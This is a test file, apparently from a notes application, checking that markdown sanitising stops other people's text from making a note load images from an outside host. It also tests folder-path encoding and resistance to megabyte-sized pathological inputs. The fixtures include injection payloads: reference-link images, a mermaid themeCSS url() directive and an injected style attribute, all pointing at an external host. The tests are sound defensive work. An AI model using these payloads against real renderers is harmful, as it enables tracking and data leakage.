    const named = [['See ![Logo] here', `[Logo]: ${E}/x.png`], ['See ![x][r]', `[r]: ${E}/x.png`], ['![][1]', `[1]: ${E}/x.png`], ['![Logo]', `> [logo]:\n> ${E}/x.png`], ['![My\nlogo]', `[my logo]: ${E}/x.png`], ['![My "logo"][]', `[my\n"LOGO"]: ${E}/x.png`], ['Wow![^2]', `[^2]: ${E}/x.png`]]
    const given = named.flatMap(([mine, theirs]) => [note(mine, theirs), note(mine, 'Fine.', theirs)].filter((x) => asks(x) || !x.includes(mine)))
    ok(!given.length, 'a picture you named with no address isn\'t given one by somebody else\'s words', given)
    ok(named.every(([mine, theirs]) => asks(`${mine}\n\n${theirs}`)), '(each would load one as it is)')
    const yours = `![Logo][mine]\n\n[mine]: ${G}/logo.png\n\nif a <b\n\n<img src="${G}/b.png">`
    ok(note(yours, 'And [the plan][p].\n\n[p]: https://example.com').includes(yours), 'your own stay as you wrote them')
    const theirs = 'The [plan]: due. See [x][a].\n\n[a]: https://example.com\n\nOne<br>two, <b>three</b>[^1].\n\n[^1]: Since May.'
    ok(note('See ![Logo] here', theirs).endsWith(theirs) && note('if a <b then', theirs).endsWith(theirs), 'nor is anybody else\'s changed for it, but the name you used and a tag with something said in it', [note('See ![Logo] here', theirs), note('if a <b then', theirs)])
    const [flow, set] = [`${F}mermaid\ngraph TD\n  A-->B`, `%%{init: {"themeCSS": "*{background:url(${E}/x.png)}"}}%%\n${F}\n\nMore.`]
    ok(note(flow, set).includes(`${flow}\n${F}\n\n%%{init`) && note(`~~~js\nx`, 'Fine.').includes('~~~js\nx\n~~~\n\nFine.') && ['- a\n  ```js\n  x', '<!--\n```\n-->', '```\nx\n```', 'a\n~~~\nx\n~~~'].every((x) => note(x, 'Fine.').endsWith(`${x}\n\nFine.`)), 'a block of code you didn\'t end ends with your words, so nothing after it is drawn in it', [note(flow, set), note(`~~~js\nx`, 'Fine.')])
    const taken = note('<div>\nif a <b', `style="background:url(${E}/x.png)"> <pre>\n</div>`, '<pre>')
    ok(/< pre>/.test(taken) && taken.includes('if a <b'), 'and a tag you didn\'t end isn\'t one somebody else can put in a page\'s own HTML', taken)
    const folders = ['Sprint #12', 'C# talk', 'Sprint #12 `api`', '100% & more', 'Style guide', 'Link review', 'A [b] = 50%', 'it\'s (a) "b"', '会议 ü']
    const opens = folders.filter((name) => { const md = `![Shot 0:12](<${folderIn(name)}/01-001.png>)`; const src = /<img src="([^"]*)"/.exec(marked.parse(unpicturedNote(md)))?.[1]; return unpicturedNote(md) !== md || !src || decodeURIComponent(new URL(src.replaceAll('&amp;', '&').replaceAll('&#39;', "'"), 'file:///notes/').pathname) !== `/notes/${name}/01-001.png` })
    ok(!opens.length, 'a meeting\'s screenshots open from a folder with a #, a backtick or a tag\'s name in it', opens)
  })
  await part('read in moments', async () => {
    const took = {}
    for (const u of ['![a][', '![', '![](', '![a', '!', '<', '<a b=c ', '<!--', '`', '`a` ', '```\n', '~~~\n', '```mermaid\n', '- ```mermaid\n', '[^1]: ~~~mermaid\n\n', '`a:', '<a href="x">\n`b`\n', '\n<b>', '[a](b) `c`\n', '\n', '\n%% x', ']:', '![x]: ', '~a', '<x:/a', '<a@b.c', 'style a b:c\n']) {
      const x = `${u.repeat(Math.ceil(1e6 / u.length))}\n\n<i>x</i>\n\n![x](${E}/x.png)`
      for (const [how, fn] of [['a line', unpictured], ['a note', unpicturedNote], ['your own', (y) => { const keep = keeper(); return unpicturedNote(`${keep(y.replace(E, G))}\n\n<b>x</b>`, keep) }]]) { const t = performance.now(); fn(x); took[`${how} of ${JSON.stringify(u)}`] = Math.round(performance.now() - t) }
    }
    for (const [kind, u] of [['graph TD', '\n'], ['graph TD', '<'], ['graph TD', ';style '], ['graph TD', '~a'], ['graph TD', '%% x\n'], ['stateDiagram-v2', ' style'], ['stateDiagram-v2', ' '], ['C4Context', 'Color="'], ['C4Context', 'UpdateRelStyle'], ['sequenceDiagram', ' end'], ['graph TD', '#a']]) {
      const x = fence('mermaid', `${kind}\n${u.repeat(Math.ceil(1e6 / u.length))}`)
      const t = performance.now(); unpicturedNote(x); took[`${kind} of ${JSON.stringify(u)}`] = Math.round(performance.now() - t)
    }
    ok(Object.values(took).every((ms) => ms < 1000), 'a megabyte of marks in a note is read in under a second', Object.fromEntries(Object.entries(took).sort((a, b) => b[1] - a[1]).slice(0, 6)))
  })
} catch (e) { ok(false, `crashed: ${e.stack}`) } finally {
  for (const x of pages) await x.ctx.close().catch(() => {})
  await b.close().catch(() => {})
  model.stop?.()
  kit.stop()
  web.close()
}
process.exit(done().fail ? 1 : 0)
